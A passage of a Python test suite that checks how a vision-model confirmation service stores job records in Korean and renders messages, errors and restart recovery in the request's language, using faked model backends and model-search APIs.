        confirm._backend = improve._vlm_backend = lambda: (self.EXT, None)
        confirm._external_job = improve._vlm_job = lambda *a, **k: None
        try:
            return fn()
        finally:
            svc.get_run, svc.store.get_plan, svc.local_vlm, confirm._backend, confirm._external_job, improve._vlm_backend, improve._vlm_job = old

    def test_job_records_are_written_in_korean_whatever_language_started_them(self):
        """Even when model confirmation · 'unknown' improvement is started by an English request, the job record (the quote's basis) is source text — the same as a record started by a Korean request."""
        from tasks import confirm, improve

        def go(lang, tag):
            out = {}
            ext = self.fake_run(f"run_job_ext_{tag}")
            qid = confirm.state(self.svc, ext)["methods"][2]["quote_id"]
            self.under(lang, lambda: confirm.start_model(self.svc, ext, {"consent": {"external_send": True}, "expected_quote_id": qid}, "external_vlm"))
            out["external"] = json.loads((self.svc.store.run_dir(ext) / confirm.JOB).read_text(encoding="utf-8"))["estimate"]
            loc = self.fake_run(f"run_job_loc_{tag}")
            self.under(lang, lambda: confirm.start_model(self.svc, loc, {}, "local_vlm"))
            out["local"] = json.loads((self.svc.store.run_dir(loc) / confirm.JOB).read_text(encoding="utf-8"))["estimate"]
            imp = self.fake_run(f"run_job_imp_{tag}")
            oq = improve.options(self.svc, imp)["options"][0]["quote_id"]
            job = self.under(lang, lambda: improve.start(self.svc, imp, {"option_id": "vlm_verify", "consent": {"external_send": True}, "expected_quote_id": oq}))
            out["improve"] = self.svc.get_improvement(job["improvement_id"])["estimate"]
            return out
        ko, en = self.with_fakes(lambda: go("ko", "ko")), self.with_fakes(lambda: go("en", "en"))
        self.assertEqual(en, ko)
        self.assertEqual((ko["external"]["basis"], ko["local"]["basis"], ko["improve"]["basis"]),
                         (KO["StatusSentencesAreResolvedWhereTheyLeave.test_job_records_are_written_in_korean_whatever_language_started_them.1"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_job_records_are_written_in_korean_whatever_language_started_them.2"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_job_records_are_written_in_korean_whatever_language_started_them.3"]))

    def test_work_records_are_stored_in_korean_and_read_in_the_request_language(self):
        """Job records (confirmation jobs · quick answers · improvements) keep the source text in place and the ids and values in a side field, and come out in that request's language when read. The side field never goes out.
        A source-language (Korean) request gets the kept text as is. Actually goes through the exits (the service's start · lookup · stop · list · error details) and the sentence spots of the job thread."""
        import contextlib
        import sllm_runtime as SL
        from tasks import confirm, improve, quick_answer, vlm_verify
        real_job, real_run, real_vlm = confirm._external_job, quick_answer._run, improve._vlm_job
        WHO_EXT = KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.1"]

        def leaves(o):                                                                         # outgoing data: JSON, with no side field
            self.assertNotIn(i18n.SIDE, json.dumps(o, ensure_ascii=False))
            return o

        def hangul(o, *keys):
            return [p for p, s in _strings({k: o[k] for k in keys if k in o}) if HANGUL.search(s)]

        def job_of(rid):
            return json.loads((self.svc.store.run_dir(rid) / confirm.JOB).read_text(encoding="utf-8"))

        def jobs():
            ext = self.fake_run("run_rec_ext")
            self.runs[ext]["input_ids"] = [self.inp["input_id"]]
            qid = confirm.state(self.svc, ext)["methods"][2]["quote_id"]
            body = {"method": "external_vlm", "consent": {"external_send": True}, "expected_quote_id": qid}
            out, status = self.under("en", lambda: self.svc.confirm(ext, body))                  # the real exit (service) — the job record of the 202
            self.assertEqual((status, leaves(out)["job"]["estimate"]["basis"]), (202, "Default estimate"))
            st = job_of(ext)
            self.assertEqual((st["estimate"]["basis"], st[i18n.SIDE]["estimate.basis"]["msg"]["id"]), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.1"], "confirm.estimate.external_default"))
            self.assertEqual(leaves(self.under("en", lambda: confirm.state(self.svc, ext)))["job"]["estimate"]["basis"], "Default estimate")
            self.assertEqual(leaves(self.svc.confirmation(ext))["confirmation"]["job"]["estimate"]["basis"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.2"])   # a source-language request gets the kept text as is
            from tasks.service import ServiceError
            with self.assertRaises(ServiceError) as cm:                                         # start again while running — the job record in the error details has no side field either
                self.under("en", lambda: self.svc.confirm(ext, body))
            self.assertEqual(leaves(self.under("en", cm.exception.body))["details"]["job"]["estimate"]["basis"], "Default estimate")
            self.assertEqual(leaves(self.under("en", lambda: self.svc.confirm(ext, {"method": "cancel"})))["job"]["estimate"]["basis"], "Default estimate")
            run, node = self.runs[ext], confirm.phrase_node(self.plans["p_" + ext])
            confirm._CANCEL.discard(ext)
            real_job(self.svc, run, st, [], {}, contextlib.nullcontext(self.EXT), node, "external_vlm")   # 0 candidates to send — only the wrap-up, no queries
            self.assertEqual(job_of(ext)["summary"], WHO_EXT)
            self.assertEqual(self.under("en", lambda: confirm.state(self.svc, ext))["job"]["summary"],
                             "Model confirmation by the external vision model. Asked: 0 of 3; yes: 0; no: 0; unsure: 0; errors: 0. Only 'yes' answers were counted as the "
                             "statement being true (confirmed by the model); 'no' answers were not counted.")
            # this PC's model: start via the service → the runtime does not connect (the last two · three or more in a row) → the two interruption sentences
            for rid, bad, want_ko in (("run_rec_lost3", {0, 1, 2}, KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.3"]),
                                      ("run_rec_lost2", {1, 2}, KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.4"])):
                loc = self.fake_run(rid)
                self.runs[loc]["input_ids"] = [self.inp["input_id"]]
                leaves(self.under("en", lambda: self.svc.confirm(loc, {"method": "local_vlm"})))
                calls = []

                def ask(backend, img, claim, timeout=60, bad=bad):
                    calls.append(1)
                    if len(calls) - 1 in bad:
                        raise ConnectionError("down")
                    return {"answer": "unsure", "reason": "", "model": "m-local"}
                old_ask = vlm_verify.ask
                vlm_verify.ask = ask
                try:
                    send = [{"object_id": f"o{i}", "condition_id": "f1", "frame_ref": {"frame_index": 0}, "bbox": [1, 1, 20, 20]} for i in range(3)]
                    conds = {"f1": {"claim": "this is a tumbler with a dent"}}
                    real_job(self.svc, self.runs[loc], job_of(loc), send, conds, contextlib.nullcontext(self.LOC),
                             confirm.phrase_node(self.plans["p_" + loc]), "local_vlm")
                finally:
                    vlm_verify.ask = old_ask
                st = job_of(loc)
                self.assertEqual((st["state"], st["error_detail"]["code"], st["error_detail"]["message"]), ("failed", "runtime_lost", want_ko))
                self.assertTrue(st["summary"].endswith(KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.5"] + want_ko), st["summary"])
                self.assertEqual(hangul(self.under("en", lambda: confirm.state(self.svc, loc))["job"], "summary", "error_detail"), [])
            # failed to start: setting up the connection section for this PC's model failed — closes without querying a single image
            sl = self.fake_run("run_rec_nostart")
            keep_session = self.svc.local_vlm.session

            def no_session(*a, **k):
                raise SL.SllmError("unavailable", i18n.Msg("confirm.local.sample_mode"))
            self.svc.local_vlm.session = no_session
            try:
                out, _ = self.under("en", lambda: self.svc.confirm(sl, {"method": "local_vlm"}))
            finally:
                self.svc.local_vlm.session = keep_session
            st = job_of(sl)
            self.assertEqual((st["state"], st["summary"]), ("failed", KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.6"] + i18n.t("confirm.local.sample_mode", "ko")[:160]))
            self.assertEqual(hangul(leaves(out)["job"], "summary", "error_detail"), [])
            # could not launch: if the runtime-side reason is a message it comes along in English; if it is text without an id, it is attached only to the source text
            for own, en_has_tail in ((i18n.Msg("confirm.local.chosen_model_gone"), True), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.7"], False)):
                loc = self.fake_run("run_rec_loc_" + ("msg" if en_has_tail else "text"))
                confirm.start_model(self.svc, loc, {}, "local_vlm")

                class Boom:
                    def __enter__(self, own=own):
                        raise SL.SllmError("memory_insufficient", own)

                    def __exit__(self, *a):
                        return False
                real_job(self.svc, self.runs[loc], job_of(loc), [], {}, Boom(), confirm.phrase_node(self.plans["p_" + loc]), "local_vlm")
                st = job_of(loc)
                why = (KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.8"]
                       + i18n.source_text(own) + ")")
                self.assertEqual((st["state"], st["error_detail"]["code"], st["error_detail"]["message"]), ("failed", "memory_insufficient", why))
                self.assertTrue(st["summary"].endswith(KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.9"] + why[:200]), st["summary"])
                en = leaves(self.under("en", lambda: confirm.state(self.svc, loc)))["job"]
                self.assertEqual(hangul(en, "summary", "error_detail", "estimate"), [])
                self.assertEqual(en["error_detail"]["message"].endswith(")"), en_has_tail)
                self.assertEqual(self.svc.confirmation(loc)["confirmation"]["job"]["error_detail"]["message"], why)       # a source-language request gets the kept text as is
            # confirming a phrase about a person: the switch is off (default — not turned on) → stops before querying
            per = self.fake_run("run_rec_person")
            st = {"job_id": "cfj_test_person", "run_id": per, "method": "local_vlm", "state": "running", "total": 1, "done": 0, "yes": 0, "no": 0, "unsure": 0,
                  "error": 0, "skipped": 0}
            send = [{"object_id": "o0", "condition_id": "f1", "frame_ref": {"frame_index": 0}, "bbox": [1, 1, 20, 20]}]
            real_job(self.svc, self.runs[per], st, send, {}, contextlib.nullcontext(self.LOC), {"params": {"about": "person", "conditions": []}}, "local_vlm")
            st = job_of(per)
            self.assertEqual((st["state"], st["stopped_by"]["code"]), ("cancelled", "policy_person_phrase_disabled"))
            self.assertTrue(st["stopped_by"]["message"].startswith(KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.10"]))
            self.assertEqual(hangul(self.under("en", lambda: confirm.state(self.svc, per))["job"], "stopped_by", "summary"), [])
            # the server came back up — the confirmation job that was running is closed as interrupted, and that sentence is also in the reading request's language
            run_dir = self.svc.store.run_dir("run_rec_restart")
            run_dir.mkdir(parents=True, exist_ok=True)
            (run_dir / confirm.JOB).write_text(json.dumps({"state": "running", "done": 1, "total": 4}), encoding="utf-8")
            confirm.recover(self.svc)
            self.assertEqual(job_of("run_rec_restart")["summary"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.jobs.11"])
            self.assertEqual(i18n.show(job_of("run_rec_restart"), lang="en")["summary"],
                             "The server restarted, so the model confirmation stopped at 1 of 4. Answers already received are kept.")

        def every_start_failure():
            for code in confirm._LOCAL_START_WHY:                                               # the seven reasons the runtime could not be launched — all in both languages
                msg, src = confirm._job_error(SL.SllmError(code), "local_vlm")
                self.assertIsNone(src)
                self.assertEqual(msg.text("ko"), i18n.t(f"confirm.local_start.{code}", "ko"))
                self.assertFalse(HANGUL.search(msg.text("en")), code)
            msg, src = confirm._job_error(ValueError(KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.every_start_failure.1"]), "local_vlm")                  # other errors: text as is
            self.assertEqual((msg, src), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.every_start_failure.2"], None))

            class Odd(Exception):                                                              # a .msg that is not a message (as in JSONDecodeError) is not used — the source text stays
                msg = "Expecting value"
            self.assertEqual(confirm._job_error(Odd("Expecting value: line 1 column 1 (char 0)"), "external_vlm")[0], "Expecting value: line 1 column 1 (char 0)")

        def quick():
            fake = (KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.quick.1"], "https://api.openai.com/v1/chat/completions", "k_fake_value", "model-not-in-price-table")
            old = quick_answer._backend, quick_answer._run, quick_answer._plan
            quick_answer._backend, quick_answer._run = (lambda: (fake, None)), (lambda *a: None)
            try:
                q = quick_answer.quote(self.svc, self.inp["input_id"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.quick.2"])
                start = {"input_id": self.inp["input_id"], "text": KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.quick.3"], "consent": {"external_send": True}, "expected_quote_id": q["quote_id"]}
                rec = leaves(self.under("en", lambda: self.svc.start_quick_answer(start)))
                self.assertFalse(HANGUL.search(rec["what_was_sent"] + rec["note"]))
                ko, en = self.svc.get_quick_answer(rec["quick_answer_id"]), leaves(self.under("en", lambda: self.svc.get_quick_answer(rec["quick_answer_id"])))
                self.assertEqual(ko["note"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.quick.4"])
                self.assertEqual(hangul(en, "what_was_sent", "note", "estimate"), [])
                quick_answer._plan = old[2]
                stored = json.loads((self.svc._quick_dir() / f"{rec['quick_answer_id']}.json").read_text(encoding="utf-8"))
                gone = dict(self.inp, file="no-such-file.png")                                     # the image file could not be read — goes through the real _images · _jpeg
                real_run(self.svc, {**stored, "state": "running"}, fake, gone)
                ko = self.svc.get_quick_answer(rec["quick_answer_id"])
                self.assertEqual((ko["state"], ko["error"]), ("failed", {"code": "input_decode_failed", "message": KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.quick.5"], "retryable": False}))
                self.assertEqual(self.under("en", lambda: self.svc.get_quick_answer(rec["quick_answer_id"]))["error"]["message"], "The input image could not be read.")
                old_vf = improve.video_frame
                improve.video_frame = lambda *a, **k: None                                       # not a single frame could be read from the video
                try:
                    with self.assertRaises(quick_answer.QuickError) as cm:
                        quick_answer._images(self.svc, {**self.svc.store.get_input(self.inp["input_id"]), "probe": {"frames": 30, "fps": 10.0}}, {"mode": "video", "frames": 3})
                finally:
                    improve.video_frame = old_vf
                self.assertEqual((cm.exception.code, cm.exception.message, cm.exception.msg.text("en")),
                                 ("input_decode_failed", KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.quick.6"], "No frames could be read from the video."))
                import cv2
                old_enc = cv2.imencode
                cv2.imencode = lambda *a, **k: (False, None)                                    # could not convert to JPEG — both quick answer and VLM confirmation
                try:
                    with self.assertRaises(quick_answer.QuickError) as cm:
                        quick_answer._jpeg(__import__("numpy").zeros((4, 4, 3), "uint8"))
                    with self.assertRaises(ValueError) as cv:
                        vlm_verify._jpeg_data_uri(__import__("numpy").zeros((4, 4, 3), "uint8"))
                finally:
                    cv2.imencode = old_enc
                self.assertEqual((cm.exception.code, cm.exception.msg.id), ("frame_encode_failed", "quick.frame_encode_failed"))
                self.assertEqual((str(cv.exception), cv.exception.msg.id), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.quick.7"], "quick.frame_encode_failed"))
            finally:
                quick_answer._backend, quick_answer._run, quick_answer._plan = old

        def review():
            imp = self.fake_run("run_rec_imp")
            self.runs[imp]["input_ids"] = [self.inp["input_id"]]
            job = leaves(self.under("en", lambda: self.svc.start_improvement(imp, {"option_id": "user_review",
                                                                                 "labels": [{"object_id": "nope", "condition_id": "f1", "answer": "yes"}]})))
            st = json.loads((self.svc._imp_dir() / f"{job['improvement_id']}.json").read_text(encoding="utf-8"))
            self.assertEqual((st["rejected"][0]["why"], st["rejected"][0]["reason_code"]), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.review.1"], "invalid_label"))
            self.assertEqual(st["summary"], f"{KO['StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.review.2']}{improve.USER_REVIEW_REMEASURE}{KO['StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.review.3']}")
            en = leaves(self.under("en", lambda: self.svc.get_improvement(job["improvement_id"])))
            self.assertEqual((en["rejected"][0]["reason_code"], hangul(en, "rejected", "summary")), ("invalid_label", []))
            self.assertEqual([s for r in self.under("en", lambda: self.svc.list_improvements(imp)) for s in [r.get("summary") or ""] if HANGUL.search(s)], [])
            # external VLM improvement: through the real job thread — three answers (a non-JSON answer · an error · yes)
            vimp = self.fake_run("run_rec_vimp")
            self.runs[vimp]["input_ids"] = [self.inp["input_id"]]
            self.plans["p_" + vimp]["nodes"][1]["params"]["role_id"] = "o"                     # the role the verdict node picks (a field the fake plan lacked)
            oq = improve.options(self.svc, vimp)["options"][0]["quote_id"]
            job = leaves(self.under("en", lambda: self.svc.start_improvement(vimp, {"option_id": "vlm_verify", "consent": {"external_send": True}, "expected_quote_id": oq})))
            replies = iter([{"answer": "unsure", "reason": KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.review.4"], "model": "fake-vlm", "reason_code": "reply_not_json", "reply": "not json"},
                            improve.ImproveError("input_missing", i18n.Msg("improve.input_frame_unreadable")),
                            {"answer": "yes", "reason": "a dent is visible", "model": "fake-vlm"}])

            def ask(*a, **k):
                r = next(replies)
                if isinstance(r, Exception):
                    raise r
                return r
            old_ask = vlm_verify.ask
            vlm_verify.ask = ask
            try:
                st = json.loads((self.svc._imp_dir() / f"{job['improvement_id']}.json").read_text(encoding="utf-8"))
                real_vlm(self.svc, st, self.runs[vimp], self.plans["p_" + vimp], self.EXT)
            finally:
                vlm_verify.ask = old_ask
            st = json.loads((self.svc._imp_dir() / f"{job['improvement_id']}.json").read_text(encoding="utf-8"))
            self.assertEqual([a["reason"] for a in st["answers"]], [KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.review.5"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.review.6"], "a dent is visible"])
            self.assertTrue(st["summary"].startswith(KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.review.7"]), st["summary"])
            en = leaves(self.under("en", lambda: self.svc.get_improvement(job["improvement_id"])))
            self.assertEqual([a["reason"] for a in en["answers"]], ["Format error: not json", "ImproveError: " + i18n.t("improve.input_frame_unreadable", "en"), "a dent is visible"])
            self.assertEqual(hangul(en, "summary", "estimate"), [])
        self.with_fakes(jobs)
        every_start_failure()
        quick()
        self.with_fakes(review)
        for d, rid, key in ((self.svc._quick_dir(), "qa_rec_restart", "quick_answer_id"), (self.svc._imp_dir(), "imp_rec_restart", "improvement_id")):
            (d / f"{rid}.json").write_text(json.dumps({key: rid, "state": "running", "run_id": "run_x", "input_id": "in_x"}), encoding="utf-8")
        self.svc.recover()                                                                     # the server came back up — the sentence that closes the interrupted record is also in the reading request's language
        self.assertEqual(self.svc.get_quick_answer("qa_rec_restart")["error"]["message"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_work_records_are_stored_in_korean_and_read_in_the_request_language.2"])
        for got in (self.under("en", lambda: self.svc.get_quick_answer("qa_rec_restart")), self.under("en", lambda: self.svc.get_improvement("imp_rec_restart"))):
            self.assertEqual((got["error"]["code"], bool(HANGUL.search(got["error"]["message"]))), ("server_restarted", False))
        bad = {"improvement_id": "imp_rec_bad", "run_id": "run_rec_imp", "state": "succeeded", i18n.SIDE: {"summary": {"msg": {"id": "improve.interrupted"}, "src": "x"}}}
        (self.svc._imp_dir() / "imp_rec_bad.json").write_text(json.dumps(bad), encoding="utf-8")   # a tampered record with only the side field left, without the field — list and lookup do not crash
        self.assertEqual(leaves(self.under("en", lambda: self.svc.get_improvement("imp_rec_bad")))["state"], "succeeded")
        self.assertIn("imp_rec_bad", [r["improvement_id"] for r in self.under("en", lambda: self.svc.list_improvements("run_rec_imp"))])

    def test_the_command_record_comes_before_the_copy_and_odd_records_do_not_stop_recovery(self):
        """Even if building the copy to send out fails, the command record stays — resending the same command returns that record, not a new paid job.
        A tampered record whose side field is not a dict does not block restart recovery either. A quick answer whose live frame could not be decoded can be retried."""
        from tasks import confirm, quick_answer
        fake = (KO["StatusSentencesAreResolvedWhereTheyLeave.test_the_command_record_comes_before_the_copy_and_odd_records_do_not_stop_recovery.1"], "https://api.openai.com/v1/chat/completions", "k_fake_value", "model-not-in-price-table")
        old = quick_answer._backend, quick_answer._run, i18n.show
        quick_answer._backend, quick_answer._run = (lambda: (fake, None)), (lambda *a: None)
        try:
            q = quick_answer.quote(self.svc, self.inp["input_id"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_the_command_record_comes_before_the_copy_and_odd_records_do_not_stop_recovery.2"])
            body = {"input_id": self.inp["input_id"], "text": KO["StatusSentencesAreResolvedWhereTheyLeave.test_the_command_record_comes_before_the_copy_and_odd_records_do_not_stop_recovery.3"], "consent": {"external_send": True}, "expected_quote_id": q["quote_id"],
                    "command_id": "cmd_i18n_copy_fails"}

            def boom(*a, **k):
                raise RuntimeError("copy failed")
            i18n.show = boom
            with self.assertRaises(RuntimeError):
                self.svc.start_quick_answer(dict(body))
            i18n.show = old[2]
            first = self.svc.store.get_command("cmd_i18n_copy_fails")
            self.assertTrue(first and first.get("quick_answer_id"))
            again = self.svc.start_quick_answer(dict(body))                                     # same command — same record (not sent again)
            self.assertEqual(again["quick_answer_id"], first["quick_answer_id"])
            self.svc.session_frame_age = lambda sid: (b"not an image", 0.2)                   # the live frame could not be decoded
            with self.assertRaises(quick_answer.QuickError) as cm:
                quick_answer._images(self.svc, {"session_id": "s1"}, {"mode": "session_frame"})
            self.assertEqual((cm.exception.code, cm.exception.retryable), ("input_decode_failed", True))
            self.svc.session_frame_age = lambda sid: (b"not an image", 12.0)                  # the input stopped 12 s ago — 'the current scene' is not answered with it
            with self.assertRaises(quick_answer.QuickError) as cm:
                quick_answer._images(self.svc, {"session_id": "s1"}, {"mode": "session_frame"})
            self.assertEqual((cm.exception.code, cm.exception.retryable), ("session_stalled", True))
            self.assertIn("12", i18n.render(cm.exception.msg, "en"))
            del self.svc.session_frame_age
        finally:
            quick_answer._backend, quick_answer._run, i18n.show = old
        def improvement_part():                                                                # same for improvement — the command record comes before the copy
            imp = self.fake_run("run_i18n_copy_fails")
            self.runs[imp]["input_ids"] = [self.inp["input_id"]]
            body = {"option_id": "user_review", "labels": [{"object_id": "nope", "condition_id": "f1", "answer": "yes"}], "command_id": "cmd_i18n_imp_copy_fails"}
            keep_show = i18n.show

            def boom(*a, **k):
                raise RuntimeError("copy failed")
            i18n.show = boom
            try:
                with self.assertRaises(RuntimeError):
                    self.svc.start_improvement(imp, dict(body))
            finally:
                i18n.show = keep_show
            prev = self.svc.store.get_command("cmd_i18n_imp_copy_fails")
            self.assertTrue(prev and prev.get("improvement_id"))
            self.assertEqual(self.svc.start_improvement(imp, dict(body))["improvement_id"], prev["improvement_id"])
        self.with_fakes(improvement_part)
        (self.svc._quick_dir() / "qa_i18n_odd.json").write_text(json.dumps({"quick_answer_id": "qa_i18n_odd", "state": "running", i18n.SIDE: None}), encoding="utf-8")
        run_dir = self.svc.store.run_dir("run_i18n_odd")
        run_dir.mkdir(parents=True, exist_ok=True)
        (run_dir / confirm.JOB).write_text(json.dumps({"state": "running", "done": 0, "total": 1, i18n.SIDE: []}), encoding="utf-8")
        self.svc.recover()
        self.assertGreaterEqual(confirm.recover(self.svc), 1)
        self.assertEqual(self.svc.get_quick_answer("qa_i18n_odd")["state"], "interrupted")

    def test_a_vlm_reply_that_is_not_json_is_named(self):
        """The VLM gave a non-JSON answer — the original text ('format error: …' in Korean) stays, and the reason name (reply_not_json) and the received text are given with it (the improvement record renders it again as a message)"""
        import numpy as np
        import llm_router
        from tasks import vlm_verify

        class Resp:
            def json(self):
                return {"choices": [{"message": {"content": "not json at all"}}]}
        old = llm_router.post_chat
        llm_router.post_chat = lambda backend, body, purpose, timeout=60: (Resp(), backend)        # sends nothing
        try:
            a = vlm_verify.ask(self.EXT, np.zeros((8, 8, 3), np.uint8), "this is a cup")
        finally:
            llm_router.post_chat = old
        self.assertEqual((a["answer"], a["reason"], a["reason_code"], a["reply"]), ("unsure", KO["StatusSentencesAreResolvedWhereTheyLeave.test_a_vlm_reply_that_is_not_json_is_named.1"], "reply_not_json", "not json at all"))

    def test_the_default_model_search_failure_comes_in_the_request_language(self):
        import huggingface_hub
        from tasks import model_library

        class Offline:                                                                         # does not search — only simulates the failure
            def list_models(self, **k):
                raise RuntimeError("offline")
        old = huggingface_hub.HfApi
        huggingface_hub.HfApi = Offline
        try:
            with self.assertRaises(model_library.LibraryError) as cm:
                model_library.search("pothole")
        finally:
            huggingface_hub.HfApi = old
        self.assertEqual((cm.exception.code, cm.exception.message), ("search_failed", KO["StatusSentencesAreResolvedWhereTheyLeave.test_the_default_model_search_failure_comes_in_the_request_language.1"]))
        self.assertEqual(cm.exception.msg.text("en"), "Hugging Face search failed: RuntimeError: offline")

    def test_everything_that_leaves_is_plain_data_in_english(self):
        """At every exit where inner data carrying messages leaves: for an English request it is JSON-serializable and no Korean is left (confirmation status · human confirmation · improvement options · error details · model candidates).
        This is the status before a job starts — the job records after it starts (job · records) are stored data, so they come out as source text (the test above pins that; rendering on read belongs to the stored-sentences stage)."""
        import types
        import huggingface_hub
        from tasks import confirm, improve, model_library, model_sources
        from tasks.service import ServiceError

        def hangul(data):
            return [p for p, s in _strings(json.loads(json.dumps(data, ensure_ascii=False))) if HANGUL.search(s) and not p.endswith((".label", ".object_noun"))]

        def go():
            rid = self.fake_run("run_exits")
            st = confirm.state(self.svc, rid)
            self.assertEqual((st["state"], len(st["targets"]), hangul(st)), ("pending", 3, []))
            self.assertTrue(st["summary"].startswith("Confirmation targets: 3. Of that number, statement true: 0 "), st["summary"])
            got = confirm.apply_user(self.svc, rid, {"verdicts": [{"object_id": "o0", "condition_id": "f1", "verdict": "true"}, {"object_id": "zz", "condition_id": "f1", "verdict": "true"}]})
            self.assertEqual((got["accepted"], len(got["not_accepted"]), hangul(got)), (1, 1, []))
            with self.assertRaises(ServiceError) as cm:
                self.svc._cfcall(lambda c: c.apply_user(self.svc, rid, {"verdicts": [{"object_id": "zz", "condition_id": "f1", "verdict": "true"}]}))
            self.assertIsInstance(cm.exception.details["not_accepted"][0]["why"], i18n.Msg)
            self.assertEqual(hangul(cm.exception.body()), [])
            op = improve.options(self.svc, rid)
            self.assertEqual(([o["available"] for o in op["options"]], hangul(op)), ([True, True], []))
        self.under("en", lambda: self.with_fakes(go))
        # model candidates: fake file lists · configs of Hugging Face repositories and fake Kaggle responses (nothing is downloaded)
        repos = {"u/pt-only": {"files": {"best.pt": 5}, "lib": "ultralytics"}, "u/odd": {"files": {"config.json": 1, "model.safetensors": 9}, "cfg": {"hello": 1}},
                 "u/onnx": {"files": {"model.onnx": 4000000}}, "u/other": {"files": {"config.json": 1, "model.safetensors": 9, "preprocessor_config.json": 1},
                                                                             "cfg": {"model_type": "detr", "id2label": {"0": "cat"}}, "pre": {"image_processor_type": "x"}}}

        class Api:
            def model_info(self, hf_id, files_metadata=True):
                r = repos[hf_id]
                return types.SimpleNamespace(siblings=[types.SimpleNamespace(rfilename=k, size=v) for k, v in r["files"].items()], tags=[], sha="rev1", downloads=1,
                                             last_modified=None, library_name=r.get("lib"))

            def list_models(self, **kw):
                return [types.SimpleNamespace(id=k) for k in repos]

        def download(hf_id, name, revision=None):
            p = self.root / "hf" / hf_id.replace("/", "__") / name
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(json.dumps(repos[hf_id].get("cfg" if name == "config.json" else "pre") or {}), encoding="utf-8")
            return str(p)
        kaggle = {"models": [{"ref": "a/b", "instances": [{"framework": "PyTorch"}, {"framework": "tfLite"}]}, {"ref": "c/d"}]}
        old = huggingface_hub.HfApi, huggingface_hub.hf_hub_download, model_sources._get, os.environ.get("EFANTAS_EXTRA_MODELS")
        huggingface_hub.HfApi, huggingface_hub.hf_hub_download = Api, download
        model_sources._get = lambda url, params, headers=None: types.SimpleNamespace(status_code=200, json=lambda: kaggle)
        os.environ["EFANTAS_EXTRA_MODELS"] = str(self.root / "extra.json")
        try:
            found = self.under("en", lambda: model_library.search("pothole", 10))
            self.assertEqual((len(found["candidates"]), found["inspect_errors"], hangul(found)), (4, 0, []))
            self.assertEqual(sorted(c["why_not"] is None for c in found["candidates"]), [False, False, False, True])
            self.assertIn("export_hint", next(c for c in found["candidates"] if c["hf_id"] == "u/pt-only"))
            other = next(c for c in found["candidates"] if c["hf_id"] == "u/other")   # a transformers candidate without a tag (unknown) also gets the notice on its card — the same notice asked before downloading
            self.assertEqual((other["license_notice"]["consent_key"], other["license_notice"]["target"]),
                             ("license_notice_unclear", {"hf_id": "u/other", "revision": "rev1", "file": "model.safetensors"}))
            self.assertTrue(other["license_notice"]["text"].startswith("License of this model: no license stated in the repository. "), other["license_notice"]["text"])
            ko = model_library.search("pothole", 10)
            self.assertEqual(next(c for c in ko["candidates"] if c["hf_id"] == "u/odd")["why_not"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_everything_that_leaves_is_plain_data_in_english.1"])
            kg = self.under("en", lambda: model_sources.search("kaggle", "pothole"))
            self.assertEqual((len(kg["candidates"]), hangul(kg)), (3, []))
            self.assertEqual(model_sources.search("kaggle", "pothole")["candidates"][0]["why_not"],
                             KO["StatusSentencesAreResolvedWhereTheyLeave.test_everything_that_leaves_is_plain_data_in_english.2"])   # Kaggle models are not installed (no isolated conversion)
            with self.assertRaises(model_library.LibraryError) as cm:
                model_library.search(KO["StatusSentencesAreResolvedWhereTheyLeave.test_everything_that_leaves_is_plain_data_in_english.3"])
            self.assertEqual((cm.exception.message, cm.exception.msg.id), (KO["StatusSentencesAreResolvedWhereTheyLeave.test_everything_that_leaves_is_plain_data_in_english.4"], "model.search.concept_not_english"))
